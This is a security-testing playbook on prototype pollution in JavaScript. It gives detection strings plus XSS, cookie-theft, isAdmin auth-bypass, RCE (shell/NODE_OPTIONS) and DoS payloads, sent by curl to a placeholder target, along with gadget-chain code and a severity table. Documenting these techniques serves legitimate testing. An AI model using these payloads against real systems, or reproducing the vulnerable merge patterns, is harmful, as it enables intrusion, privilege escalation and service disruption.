# Hunt: Prototype Pollution

## Overview

Prototype pollution lets attackers modify `Object.prototype`, which is inherited by all JavaScript objects. Affects:
- **Client-side**: XSS, DOM-based attacks
- **Server-side**: RCE, auth bypass, DoS (Node.js)

## Client-Side Testing

### Detection via URL Parameters

```
# Try polluting via query string
https://target.com/?__proto__[test]=argus
https://target.com/?__proto__.test=argus
https://target.com/?constructor.prototype.test=argus

# After loading page, check in console:
{}['test']     # → 'argus'? Prototype polluted!
```

### Detection via URL Fragment / Hash

```
https://target.com/#__proto__[test]=argus
https://target.com/#?__proto__[test]=argus
```

### Detection via JSON in Body

```json
{"__proto__": {"test": "argus"}}
{"constructor": {"prototype": {"test": "argus"}}}
{"__proto__.test": "argus"}
```

After sending, check if `{}['test']` returns `argus`.

### Detection via Merge/Extend Functions

```javascript
// Vulnerable pattern (lodash.merge, jQuery.extend, _.extend)
$.extend(true, {}, JSON.parse(userInput));

// Or Object.assign vulnerability (less common)
Object.assign({}, JSON.parse(userInput));
```

## Client-Side Exploitation

### XSS via Prototype Pollution

```
# If app uses innerHTML, eval, or similar with polluted properties:
?__proto__[innerHTML]=<img src=x onerror=alert(1)>
?__proto__[value]=<svg onload=alert(1)>

# Angular-specific
?__proto__[ng-app]=
?__proto__[constructor.prototype.ngIf]=1

# DomPurify bypass (older versions)
?__proto__[FORCE_BODY]=1
```

### Cookie Theft via Pollution

```javascript
// If app does:
let opts = {};
opts.path = userInput.path;
document.cookie = "session=" + token + "; path=" + opts.path;

// Pollute:
?__proto__[path]=/ ; document.cookie="stolen="+document.cookie
```

## Server-Side Testing (Node.js)

### Via JSON Request Body

```bash
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'

# Or via constructor
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/json" \
  -d '{"constructor": {"prototype": {"isAdmin": true}}}'
```

### Auth Bypass via Pollution

```bash
# If server checks:
# if (user.isAdmin) { ... }
# And isAdmin is never set for regular users

# Pollute Object.prototype.isAdmin = true
# → all objects inherit isAdmin: true

curl -X POST https://target.com/api/users \
  -H "Authorization: Bearer REGULAR_USER_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"isAdmin": true}}'
```

### RCE via Pollution (Lodash pre-4.17.21, merge)

```bash
# Pollute shell option in child_process.exec calls
curl -X POST https://target.com/api/endpoint \
  -H "Content-Type: application/json" \
  -d '{
    "__proto__": {
      "shell": "node",
      "NODE_OPTIONS": "--inspect=0.0.0.0:1337"
    }
  }'
```

### DoS via Pollution

```bash
# Pollute toString or valueOf to break all string operations
curl -X POST https://target.com/api/endpoint \
  -d '{"__proto__": {"toString": null}}'

# Pollute JSON.stringify behavior
curl -X POST https://target.com/api/endpoint \
  -d '{"__proto__": {"toJSON": null}}'
```

## Finding Prototype Pollution in JS Source

```javascript
// Vulnerable patterns to search for in JS:
grep -r "merge\|extend\|assign\|clone\|parse\|set" *.js | grep -i "proto\|constructor"

// Lodash (older): _.merge, _.mergeWith, _.defaultsDeep
// jQuery: $.extend(true, ...)
// Hoek (older): hoek.merge
// deepmerge: merge()
```

## Gadget Chains

Prototype pollution alone is a source. Need a "gadget" to sink it:

```javascript
// Gadget 1: innerHTML
element.innerHTML = options.template;  // → XSS via __proto__.template

// Gadget 2: script src
let src = options.cdn || defaults.cdn;
script.src = src;  // → load attacker script via __proto__.cdn

// Gadget 3: eval
let fn = options.callback;
if (fn) eval(fn);  // → RCE via __proto__.callback

// Gadget 4: child_process
exec(cmd, {shell: options.shell});  // → RCE via __proto__.shell
```

## Tools

```bash
# PPScan — automated client-side detection
node ppscanner.js --url https://target.com

# Burp Extension: Server-Side Prototype Pollution Scanner

# Manual: Use browser console after each URL variation
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Client-side → XSS | High |
| Server-side → auth bypass (isAdmin) | Critical |
| Server-side → RCE | Critical |
| Server-side → DoS | Medium |
| Prototype pollution confirmed, no gadget found | Medium |
